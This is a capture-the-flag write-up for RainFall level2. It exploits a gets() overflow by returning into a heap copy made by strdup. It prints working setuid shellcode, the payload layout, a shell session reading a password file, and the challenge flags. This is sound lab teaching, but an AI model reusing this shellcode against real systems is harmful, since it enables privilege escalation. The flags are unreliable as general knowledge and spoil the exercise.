# level2

| | |
| --- | --- |
| login | `level2` / `53a4a712787f40ec66c3c26c1f4b164dcad5552b038bb0addd69bf5bf6fa8e77` (level1's flag) |
| next pass (level3) | `492deb0e7d14c4b5695173cca843c4384fe52d0857c2b0718e1a521a4d33ec02` |

Another setuid binary, owned by level3. This one echoes your line back and exits:

```bash
level2@RainFall:~$ echo hi | ./level2
hi
```

Same `gets()` smell as level1, so the same move: overflow the buffer, return to shellcode on
the stack. Except this one checks the exit, so that doesn't work straight off.

`p()` reads with `gets()`, then does something level1 didn't (see `source`):

```
80484e7:  lea  eax,[ebp-0x4c]       ; buf
80484ed:  call gets                 ; same unbounded read
80484f2:  mov  eax,[ebp+0x4]        ; the saved return address
80484fb:  and  eax,0xb0000000
8048500:  cmp  eax,0xb0000000
8048505:  jne  8048527              ; else printf(addr); _exit(1)
```

Before returning it looks at its own saved return address, and if
`(addr & 0xb0000000) == 0xb0000000` it prints it and bails. That one mask bans the entire stack
(`0xbfff...`) and all of libc (`0xb7...`). No return-to-stack shellcode, no textbook ret2libc.
Both obvious doors walled off.

But look at the next thing it does:

```
8048538:  call strdup
```

`strdup(buf)` mallocs a copy of our input on the heap, down around `0x0804....`, nowhere near
`0xb0000000`. The check never looks there.

## the plan

1. ASLR is off (`cat /proc/sys/kernel/randomize_va_space` -> `0`), so the strdup copy lands at
   a fixed address every run. Break right after the `strdup` and read the pointer:

   ```
   (gdb) break *0x804853d
   (gdb) run < input
   (gdb) print/x $eax      ->  0x0804a008
   ```

2. The stack is executable (`GNU_STACK` is `RWE`), and on i386 that flips `READ_IMPLIES_EXEC`,
   so every readable page, heap included, is also executable. Shellcode on the heap runs.

3. So: shellcode at the front of the input. `strdup` mirrors it to `0x0804a008`. Overwrite the
   saved return address with `0x0804a008`, and `p()` returns straight into the heap shellcode.
   The return address is 80 bytes in (buffer at `ebp-0x4c` = 76, plus the saved `ebp`); a cyclic
   pattern confirms it, landing `0x37634136` (`"6Ac7"`) in EIP, which the lookup puts at 80:

   ```
   (gdb) run < pattern
   eip  0x37634136   0x37634136
   ```

One catch: the binary is setuid level3, but `/bin/sh` drops the euid unless I fix it first, so
the shellcode runs `setreuid(geteuid(), geteuid())` before `execve("/bin/sh")`. That comes out
to 39 bytes, no null bytes (so it survives the `strdup`/string copy):

```
\x31\xc0\xb0\x31\xcd\x80                           ; geteuid()           -> eax
\x89\xc3\x89\xc1\x31\xc0\xb0\x46\xcd\x80           ; setreuid(eax, eax)
\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\x31\xd2\xb0\x0b\xcd\x80
                                                   ; execve("/bin/sh", 0, 0)
```

```bash
level2@RainFall:~$ (python /tmp/l2_exploit.py; cat) | ./level2
id
uid=2022(level3) gid=2021(level2) egid=100(users) groups=2022(level3),...
cat /home/user/level3/.pass
```

Payload is `[39 bytes shellcode][41 bytes filler][0x0804a008]`: `39 + 41 = 80` lands the address
exactly on the saved return.
